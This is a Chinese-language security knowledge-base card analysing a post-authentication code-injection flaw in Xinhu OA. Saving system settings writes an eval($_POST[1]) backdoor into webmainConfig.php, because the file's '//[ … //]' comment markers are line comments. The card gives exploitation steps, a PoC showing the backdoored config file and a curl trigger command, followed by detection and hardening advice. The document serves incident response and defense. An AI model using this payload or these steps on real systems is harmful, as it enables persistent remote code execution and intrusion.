---
id: web-php-rce-xinhu-savecog-config-comment-line-eval-backdoor
title: 信呼OA 系统设置保存写 webmainConfig.php：伪注释块 //[...//] 实为行注释，设置值拼在 //] 前成为可执行 eval 后门
type: scenario
domain: web
path: web/php/rce
technique: xinhu-savecog-webmainconfig-line-comment-breakout-eval
tags:
- xinhu
- oa
- php
- rce
- config-injection
- backdoor
- persistence
- incident-response
- eval
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1103
  verified_at: '2026-12-13T02:04:47+08:00'
  notes: 已对照原文与图片5-8核对：savecong请求多次出现于抓包，webmainConfig.php实际内容为//[换行后eval($_POST[1]);//]在...行内注释形态，D盾截图确认级别4内容eval后门参数$_POST[1]，与卡片一致；原文未给完整保存报文，PoC为结果文件级属合理推断并已注明；CVE-2023-1773按原文标注未独立核实；未填受影响版本符合原文；PoC未在本机执行
url: /docs/web/php/rce/web-php-rce-xinhu-savecog-config-comment-line-eval-backdoor/
draft: false
kb_aliases:
- 信呼OA 配置写入后门
- webmainConfig.php eval 后门
- savecong 写配置
- 伪注释块代码注入
- //[ //] 行注释逃逸
- 系统设置保存 RCE
---

## 一句话结论

信呼 OA 后台“系统设置”保存（`/?p=webmain&d=system&m=cog|cog&ajaxbool=true&a=savecong`）会把设置内容写进 `webmain/webmainConfig.php`：文件头部看似被 `//[` 与 `//]` 包起来的“注释块”，实际是**两行各自独立的 `//` 行注释**，被保存的值拼接在 `//]...` 之前——因此该值落在可执行代码区，尾部的 `//]` 只能注释本行剩余文字；把 `eval($_POST[1]);` 作为设置值保存后，配置文件变成常驻后门，每次请求加载配置即执行。

## 原理

- **配置文件由保存动作生成**：系统设置页的保存请求（`m=cog|cog&a=savecong`）把整份配置重写为 `webmainConfig.php`。生成模板会在 `<?php ... ?>` 头部的“修改记录”位置写入一个注释样式的注记，形如：
  `//[`（一行） + `<修改记录/设置值>//]在<时间>通过[系统→系统工具→系统设置]，保存修改了配置文件`（一行）。
- **伪注释块为什么失效**：PHP 的 `//` 是**行注释**，不是块注释。`//[` 只注释该行剩余的 `[`，下一行的内容并不在注释范围内；同行的 `//]` 也只能注释它之后的文字。于是 `<设置值>` 若被拼在 `//]` 之前，就处于 PHP 代码位置：写入 `eval($_POST[1]);` 后得到 `eval($_POST[1]);//]在...`，eval 正常执行，`//]` 之后的注记被注释掉——文件看起来像“注释块里的记录”，实际是一条 PHP 语句。
- **为什么是常驻后门**：`webmainConfig.php` 是应用全局配置文件，入口脚本几乎每个请求都会 include 它；写入的 `eval` 在每个请求生效，攻击者用任意 POST 参数（本例 `1`）即可执行代码，无需再访问额外文件。
- **攻击前提与来源**：该入口是后台功能，需要管理员会话。本例中攻击者先经弱口令/后门账户进入管理后台，再用保存接口写入配置后门；报告中的配置内容也能反证来源——注记自述“通过[系统→系统工具→系统设置]，保存修改了配置文件”，且抓包中可见连续的 `POST /?p=webmain&d=system&m=cog|cog&ajaxbool=true&a=savecong` 请求。
- **识别特征**：静态查杀（如 D盾）会把 `webmain/webmainConfig.php` 标为级别 4“内容 eval 后门 / 参数 $_POST[1]”；人工查看时 `//[` 行后紧跟 `eval($_POST[`、`assert(`、`system(` 等且以 `;//]` 收尾，即高度可疑。原文将该入口标注为 CVE-2023-1773（未独立核实），且未给出具体版本区间。
- **同类模式**：任何“把用户设置值拼进 PHP 配置文件注释区”的生成器都可能存在同样问题；若模板用 `//` 行注释做“注释块”、值又拼在行内，是否可执行只取决于值相对 `//` 标记的位置。

## 触发条件

- 目标为存在该系统设置保存实现（重写 `webmainConfig.php`）的信呼 OA 版本，且后台可达、可登录（弱口令、后门账户或其它后台入口）。
- 保存接口对设置值不做 PHP 特殊字符转义；配置文件对进程可写（保存动作本身即可写）。
- PHP 未禁用 `eval`（或可换用 `assert`/回调等可用函数）。
- 仅用于授权测试与应急分析。

## 利用步骤

1. 取得管理员会话（本例 admin 弱口令或后门账户 liujie），进入“系统工具 → 系统设置”。
2. 拦截保存请求 `POST /?p=webmain&d=system&m=cog|cog&ajaxbool=true&a=savecong`，把会被写入配置注记位置的设置值改为 PHP 代码（如 `eval($_POST[1]);`，必要时以换行调整拼接位置，使代码落在 `//]` 之前）。
3. 提交保存；查看/回读 `webmain/webmainConfig.php`，确认出现形如 `eval($_POST[1]);//]在<时间>通过[...系统设置]，保存修改了配置文件` 的内容。
4. 任意请求该应用并携带 `1=<php code>`（POST），验证命令/代码执行。
5. 应急侧清理：删除配置中的注入语句、恢复备份配置，并排查同一时段 `savecong` 请求与其它上传/配置后门。

## PoC

```php
// 保存后的 webmainConfig.php 头部（原文结果文件形态，节选）
<?php
if(!defined('HOST'))die('not access');
//[
eval($_POST[1]);//]在2024-11-16 19:52:49通过[系统→系统工具→系统设置]，保存修改了配置文件
return array(
```

```bash
# 验证后门（参数名 1 来自 eval($_POST[1])）
curl -s -X POST 'http://target/index.php' --data '1=phpinfo();'
```

说明：原文只保留了结果文件、D盾查杀截图与 `savecong` 抓包记录，未保留完整保存请求的参数名与取值，故此处无法给出精确的保存报文；PoC 为结果文件级复现，未在本机执行。

## 变体与关联

- **配置生成器同类问题**：其他 CMS 的“设置保存 → 重写配置文件”注入见 [[web-php-rce-foxcms-sitemap-config-write-include-rce]]、[[web-php-rce-cscms-plugins-setting-save-rewrite-file-write]]、[[web-php-rce-74cms-site-domain-config-var-export-injection]]。
- **信呼OA 其它入口**：上传 + `songcloudCos|runt` 重命名 getshell 见 [[web-generic-file-upload-xinhu-oa-qcloudcos-runt-fileid-upload-exec]]；`downwxpic` SSRF 读配置/文件见 [[web-generic-ssrf-xinhu-downwxpic-picurl-file-read-race]]。
- **后门排查**：D盾分级定位 eval 后门见 [[defense-incident-response-dshield-level-webshell-triage]]；主机侧进程/网络排查见 [[defense-incident-response-linux-web-intrusion-triage-checklist]]。
- **边界**：设置保存做了 PHP 转义、配置路径不可写、`eval` 被禁用、后台无可用会话时该链不成立。

## 检测与防御

- 检测：`webmainConfig.php` 出现 `eval(`/`assert(`/`$_POST[` 等代码片段，尤其是 `;//]` 形态；文件 mtime 与后台保存时间一致；访问日志/流量中出现 `p=webmain&d=system&m=cog|cog&a=savecong` 且随后出现带可疑 POST 参数的请求；D盾等工具报“内容 eval 后门”。
- 防御：后台配置生成使用 `var_export`/序列化等安全写法，禁止把设置值原样拼进 PHP 源码与注释区；设置项做类型/白名单校验；Web 进程对配置目录只读、配置变更走受控发布；禁用 `eval`；强口令并清理后门账户；对配置文件做完整性监控。
